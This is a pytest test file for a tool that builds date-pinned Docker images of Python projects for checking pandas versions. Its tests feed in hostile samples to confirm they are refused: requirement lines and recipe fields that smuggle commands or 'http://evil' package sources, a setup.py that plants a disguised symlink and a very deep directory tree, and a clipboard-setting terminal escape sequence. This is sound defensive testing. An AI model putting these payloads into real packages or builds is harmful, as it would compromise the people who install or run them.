import hashlib
import io
import json
import os
import subprocess
import tarfile
import tempfile
from dataclasses import replace

import pytest

from bitecheck import envs
from bitecheck.envs import (
    Recipe,
    Unbuildable,
    dockerfile,
    fixed_image,
    image,
    python_for,
    recipe_for,
    swap,
)
from bitecheck.sandbox import run

RECIPE = Recipe("3.12", "3.0.1", (), "2026-03-24")


@pytest.fixture
def unproxied(monkeypatch):
    monkeypatch.delenv("BITECHECK_CA_BUNDLE", raising=False)


def project(tmp_path, reqs):
    (tmp_path / "requirements.txt").write_text(reqs)
    return tmp_path


def test_version_from_pin_or_flag(tmp_path):
    p = project(tmp_path, "pandas==2.1.1\n")
    assert recipe_for(p, "2024-01-01").pandas == "2.1.1"
    assert recipe_for(p, "2024-01-01", pandas="2.2.0").pandas == "2.2.0"
    assert python_for(None, "2021-03-01") == "3.9"
    assert python_for(">=3.7,<3.9", "2026-01-01") == "3.8"


@pytest.mark.parametrize("requires_python, date, python", [
    (None, "2019-01-01", "3.7"),  # before every release in the table
    (">=3.8.1", "2020-01-01", "3.8"),  # the image holds the last patch of 3.8
    ("<3.8", "2026-01-01", "3.7"),
    (">=3.6.*", "2024-01-01", "3.12"),  # not a valid specifier: ignored
])
def test_python_for_edges(requires_python, date, python):
    assert python_for(requires_python, date) == python


def test_unknown_version_says_what_to_do(tmp_path):
    with pytest.raises(Unbuildable, match="--pandas"):
        recipe_for(project(tmp_path, "pandas>=2\n"), "2024-01-01")


def test_two_different_pins_ask_for_the_flag(tmp_path):
    with pytest.raises(Unbuildable, match="--pandas"):
        recipe_for(project(tmp_path, "pandas==2.1.1\npandas==2.2.0\n"), "2024-01-01")


def test_reads_every_requirements_file_and_pyproject(tmp_path):
    project(tmp_path, "# deps\npandas==2.1.1  # pinned\nnumpy<2\n")
    (tmp_path / "requirements-dev.txt").write_text("hypothesis\nnumpy<2\n")
    (tmp_path / "pyproject.toml").write_text(
        '[project]\nrequires-python = ">=3.9,<3.11"\ndependencies = ["idna>=3"]\n')
    assert recipe_for(tmp_path, "2024-01-01") == Recipe(  # files in name order, repeats dropped
        "3.10", "2.1.1", ("hypothesis", "numpy<2", "idna>=3"), "2024-01-01")


@pytest.mark.parametrize("encoding", ["utf-8-sig", "utf-16"])  # what Windows shells write
def test_files_with_a_byte_order_mark_are_read(tmp_path, encoding):
    (tmp_path / "requirements.txt").write_text("pandas==2.1.1\nidna\n", encoding=encoding)
    assert recipe_for(tmp_path, "2024-01-01").requires == ("idna",)


def test_hashed_pins_are_read(tmp_path, caplog):
    p = project(tmp_path, "pandas==2.1.1 \\\n    --hash=sha256:ab \\\n    --hash=sha256:cd\n"
                          "idna==3.7 --hash=sha256:ef\n")
    recipe = recipe_for(p, "2024-01-01")
    assert (recipe.pandas, recipe.requires) == ("2.1.1", ("idna==3.7",))
    assert caplog.records == []


def test_the_marker_picks_the_pin_for_the_chosen_python(tmp_path):
    p = project(tmp_path, 'pandas==1.5.3; python_version < "3.9"\npandas==2.1.1; python_version >= "3.9"\n')
    assert recipe_for(p, "2024-01-01").pandas == "2.1.1"


def test_pandas_extras_are_still_installed(tmp_path):
    recipe = recipe_for(project(tmp_path, "pandas[excel]==2.1.1\n"), "2024-01-01")
    assert (recipe.pandas, recipe.requires) == ("2.1.1", ("pandas[excel]",))


def test_requirement_lines_cannot_smuggle_anything(tmp_path):    # Review Focus 4
    p = project(tmp_path, "pandas==2.1.1\n--index-url http://evil\n-e .\ngit+https://x/y\n"
                          "six @ http://evil/six.whl\nrich; echo owned\n")
    recipe = recipe_for(p, "2024-01-01")
    assert recipe.requires == ()
    text, reqs = dockerfile(replace(recipe, requires=("numpy<2",)))
    assert "numpy<2" in reqs and "numpy<2" not in text


def test_a_marker_string_cannot_start_a_new_line_or_an_option(tmp_path):    # Review Focus 4
    (tmp_path / "pyproject.toml").write_text(
        '[project]\ndependencies = ["pandas==2.1.1", "idna", '
        '"six; extra == \'a\\u2028http://evil/six.whl #\'", '  # U+2028 ends a line for pip
        '"rich; extra == \'a --find-links http://evil\'"]\n')
    assert recipe_for(tmp_path, "2024-01-01").requires == ("idna",)


def test_dropped_lines_are_warned_about(tmp_path, caplog):
    recipe_for(project(tmp_path, "pandas==2.1.1\n-e .\n"), "2024-01-01")
    assert "'-e .'" in caplog.text and "requirements.txt" in caplog.text


def test_links_out_of_the_project_are_not_read(tmp_path):
    (tmp_path / "secret").write_text("tok3n\n")
    copy = tmp_path / "project"
    copy.mkdir()
    project(copy, "pandas==2.1.1\n")
    (copy / "requirements-extra.txt").symlink_to(tmp_path / "secret")
    assert recipe_for(copy, "2024-01-01").requires == ()


def test_dockerfile_installs_wheels_only_up_to_the_date(unproxied):
    text, reqs = dockerfile(replace(RECIPE, requires=("idna",)))
    assert reqs.splitlines() == ["pandas==3.0.1", "pytest", "coverage", "idna"]
    assert "FROM python:3.12-slim\n" in text
    assert ("RUN uv pip install --system --only-binary :all: --find-links /wheels "
            "--exclude-newer 2026-03-24T23:59:59Z --exclude-newer-package pandas=2100-01-01 -r /reqs.txt") in text
    assert "ca.crt" not in text


@pytest.mark.parametrize("field", [{"prepare": (("python", "setup.py"),)}, {"from_source": ("docopt",)}])
def test_a_recipe_that_compiles_gets_the_image_with_a_compiler(field, unproxied):
    assert "FROM python:3.12\n" in dockerfile(replace(RECIPE, **field))[0]


def test_old_pandas_uses_pip():
    text, _ = dockerfile(Recipe("3.7", "0.23.4", ("numpy<1.17",), "2019-01-01"))
    assert "uv pip" not in text.split("FROM python:3.7-slim")[1]


def test_a_proxied_machine_trusts_its_ca_and_keeps_the_proxy_out(monkeypatch):
    monkeypatch.setenv("BITECHECK_CA_BUNDLE", "/root/ca.crt")
    text, _ = dockerfile(RECIPE)
    assert text.count("COPY ca.crt /ca.crt") == 2  # both stages
    assert text.count("ENV PIP_CERT=/ca.crt SSL_CERT_FILE=/ca.crt") == 2
    assert "ARG" not in text  # HTTPS_PROXY is predefined; declaring it records it in the image


@pytest.mark.parametrize("field", [
    {"python": "3.12\nRUN echo owned"}, {"python": "3.12-slim"}, {"date": "2024-01-01; echo owned"},
    {"pandas": "1.0 @ http://evil/pandas.whl"}, {"requires": ("six @ http://evil/six.whl",)},
    {"requires": ("--index-url=http://evil",)},
])
def test_a_recipe_cannot_smuggle_anything_either(field):
    with pytest.raises(Unbuildable):
        dockerfile(replace(RECIPE, **field))


def test_swap_changes_only_pandas():
    assert swap(["numpy==2.0.1", "pandas==3.0.1"], "3.1.0") == ["numpy==2.0.1", "pandas==3.1.0"]
    assert swap(["pandas-stubs==1.0", "geopandas==1.0"], "3.1.0") == ["pandas-stubs==1.0", "geopandas==1.0"]


def docker(*args):
    return subprocess.run(["docker", *args], capture_output=True, text=True, check=True).stdout


def python(tmp_path, tag, code):
    """What `code` prints in the image, run the way tests are run."""
    for name in ("src", "out"):
        (tmp_path / name).mkdir(exist_ok=True)
    (tmp_path / "src").chmod(0o755)
    result = run(tag, ["python", "-W", "ignore", "-c", code], src=tmp_path / "src", out=tmp_path / "out",
                 seconds=120)
    assert result.code == 0, result.log
    return result.log.split()


@pytest.fixture
def built():
    """Tags that only this test builds; removed afterwards, so that the next run builds them again."""
    tags = []
    yield tags
    for tag in tags:
        subprocess.run(["docker", "rmi", tag], capture_output=True, check=False)


@pytest.mark.docker
@pytest.mark.network
def test_fixed_image_is_newer_than_the_date(tmp_path):
    recipe = Recipe("3.12", "3.0.1", (), "2026-03-24")
    fixed = fixed_image(recipe, image(recipe), "3.1.0")
    for name in ("src", "out"):
        (tmp_path / name).mkdir()
    r = run(fixed, ["python", "-c", "import pandas; print(pandas.__version__)"],
            src=tmp_path / "src", out=tmp_path / "out", seconds=60)
    assert r.log.strip() == "3.1.0"
    if proxy := os.environ.get("HTTPS_PROXY"):
        assert proxy not in docker("history", "--no-trunc", fixed) + docker("image", "inspect", fixed)


@pytest.mark.docker
@pytest.mark.network
def test_a_source_only_dependency_is_built_and_installed_once(tmp_path, built, monkeypatch):
    recipe = Recipe("3.12", "3.0.1", ("docopt",), "2026-03-24")  # docopt has never had a wheel
    built.append(tag := image(recipe))
    assert tag.startswith("bitecheck:")
    assert python(tmp_path, tag, "import docopt, shutil; print(docopt.__version__, shutil.which('gcc'))") == [
        "0.6.2", "/usr/bin/gcc"]  # what was built may need the full image's libraries

    monkeypatch.setattr(envs, "_docker_build", lambda *args: pytest.fail("built twice"))
    assert image(recipe) == tag


@pytest.mark.docker
@pytest.mark.network
def test_old_pandas_with_a_source_package_and_its_fix(tmp_path, built):
    recipe = Recipe("3.7", "0.23.4", ("numpy<1.20",), "2019-01-01", from_source=("docopt",))
    built.append(buggy := image(recipe))
    built.append(fixed := fixed_image(recipe, buggy, "0.24.0"))
    code = "import pandas, numpy, docopt; print(pandas.__version__, numpy.__version__, docopt.__version__)"
    before, after = python(tmp_path, buggy, code), python(tmp_path, fixed, code)
    assert before[0] == "0.23.4" and after[0] == "0.24.0"
    assert before[1:] == after[1:]  # only pandas differs
    packages = [set(python(tmp_path, tag, "import subprocess; subprocess.run(['pip', 'freeze'])"))
                for tag in (buggy, fixed)]
    assert {line for line in packages[0] ^ packages[1] if "==" in line} == {"pandas==0.23.4", "pandas==0.24.0"}


@pytest.mark.docker
@pytest.mark.network
def test_pandas_without_a_wheel_is_unbuildable_not_compiled(monkeypatch):
    monkeypatch.setattr(envs, "_from_source", lambda *args: pytest.fail("tried to compile pandas"))
    with pytest.raises(Unbuildable, match="pandas"):
        image(Recipe("3.12", "1.1.3", (), "2026-03-24"))


def release(version, uploaded, *, kind="sdist", yanked=False):
    return {"packagetype": kind, "yanked": yanked, "upload_time": uploaded, "url": "https://files/thing",
            "filename": f"thing-{version}.tar.gz", "digests": {"sha256": hashlib.sha256(b"sdist").hexdigest()}}


def fake_pypi(monkeypatch, releases, data=b"sdist"):
    page = json.dumps({"releases": {r["filename"][6:-7]: [r] for r in releases}}).encode()
    monkeypatch.setattr(envs, "_fetch", lambda url: page if url.endswith("/thing/json") else data)


@pytest.mark.parametrize("spec, version", [("Thing", "1.1"), ("thing<1.1", "1.0")])
def test_the_newest_source_release_by_the_date_is_downloaded(tmp_path, monkeypatch, spec, version):
    fake_pypi(monkeypatch, [
        release("1.0", "2019-01-01"), release("1.1", "2019-06-01"),
        release("1.2", "2019-07-01", yanked=True), release("1.3rc1", "2019-08-01"),
        release("1.4", "2019-09-01", kind="bdist_wheel"), release("2.0", "2021-01-01")])
    name, sdist = envs._download(spec, "2020-01-01", tmp_path)
    assert (name, sdist.name, sdist.read_bytes()) == ("thing", f"thing-{version}.tar.gz", b"sdist")


def test_a_download_that_does_not_match_pypis_hash_is_refused(tmp_path, monkeypatch):
    fake_pypi(monkeypatch, [release("1.0", "2019-01-01")], data=b"tampered")
    with pytest.raises(Unbuildable, match="hash"):
        envs._download("thing", "2020-01-01", tmp_path)
    assert list(tmp_path.iterdir()) == []


def crafted_sdist(folder, name, setup):
    """A source release of `name` whose setup.py is `setup`."""
    path = folder / f"{name}-1.0.tar.gz"
    with tarfile.open(path, "w:gz") as tar:
        for member, text in (("setup.py", setup),
                             ("PKG-INFO", f"Metadata-Version: 1.0\nName: {name}\nVersion: 1.0\n")):
            info = tarfile.TarInfo(f"{name}-1.0/{member}")
            info.size = len(text.encode())
            tar.addfile(info, io.BytesIO(text.encode()))
    return path


# plants a link that looks like a wheel, and a tree too deep for shutil.rmtree
HOSTILE = """
import os
from setuptools import setup
here = os.getcwd()
if not os.path.lexists('/out/hostile-9.9-py3-none-any.whl'):  # pip runs this file more than once
    os.symlink('/etc/hostname', '/out/hostile-9.9-py3-none-any.whl')
    os.chdir('/out')
    for _ in range(3000):
        os.mkdir('d')
        os.chdir('d')
    os.chdir(here)
setup(name='hostile', version='1.0', py_modules=[])
"""


@pytest.mark.docker
@pytest.mark.network
def test_a_hostile_build_yields_only_its_own_regular_wheel(tmp_path, monkeypatch):
    builder = envs._builder(RECIPE)
    wheels, scratch = tmp_path / "wheels", tmp_path / "scratch"
    wheels.mkdir()
    scratch.mkdir()
    sdist = crafted_sdist(tmp_path, "hostile", HOSTILE)
    monkeypatch.setattr(tempfile, "tempdir", str(scratch))
    assert envs._wheel(builder, "hostile", sdist, wheels) == "1.0"
    assert [p.name for p in wheels.iterdir()] == ["hostile-1.0-py3-none-any.whl"]
    assert list(scratch.iterdir()) == []


@pytest.mark.docker
@pytest.mark.network
@pytest.mark.parametrize("setup, said", [
    ("from setuptools import setup\nsetup(name='pandas', version='9.9', py_modules=[])\n", "pandas-9.9"),
    # an escape sequence that would set the clipboard of whoever prints the message
    ("raise SystemExit(chr(27) + ']52;c;ZXZpbA==' + chr(7) + 'no compiler for this')\n", "no compiler for this"),
])
def test_a_build_that_makes_no_wheel_of_its_own_is_unbuildable(tmp_path, setup, said):
    wheels = tmp_path / "wheels"
    wheels.mkdir()
    with pytest.raises(Unbuildable, match=said) as error:
        envs._wheel(envs._builder(RECIPE), "innocent", crafted_sdist(tmp_path, "innocent", setup), wheels)
    assert list(wheels.iterdir()) == []
    assert str(error.value).replace("\n", "").isprintable()


@pytest.mark.parametrize("buggy, pip", [("0.25.3", True), ("2.1.1", False)])
def test_fixed_image_retries_without_the_numpy_pin(monkeypatch, buggy, pip):
    monkeypatch.setattr(envs, "_freeze", lambda tag: ["numpy==1.17.0", f"pandas=={buggy}", "six==1.0"])
    tried = []

    def build(recipe, pip):
        tried.append((recipe.pandas, recipe.requires, pip))
        if len(tried) == 1:
            raise Unbuildable("conflict")
        return "bitecheck:fixed"

    monkeypatch.setattr(envs, "_image", build)
    recipe = Recipe("3.8", buggy, ("numpy<2", "setuptools<60", "six"), "2024-01-01")
    assert fixed_image(recipe, "bitecheck:buggy", "2.2.0") == "bitecheck:fixed"
    assert tried == [  # the installer follows the buggy image, whose versions are being kept
        ("2.2.0", ("numpy==1.17.0", "pandas==2.2.0", "six==1.0", "setuptools<60"), pip),
        ("2.2.0", ("pandas==2.2.0", "six==1.0", "setuptools<60", "numpy<2"), pip)]


def test_fixed_image_that_cannot_be_built_is_unbuildable(monkeypatch):
    def build(recipe, pip):
        raise Unbuildable("conflict")

    monkeypatch.setattr(envs, "_freeze", lambda tag: ["pandas==2.1.1"])
    monkeypatch.setattr(envs, "_image", build)
    with pytest.raises(Unbuildable, match="conflict"):
        fixed_image(RECIPE, "bitecheck:buggy", "3.1.0")
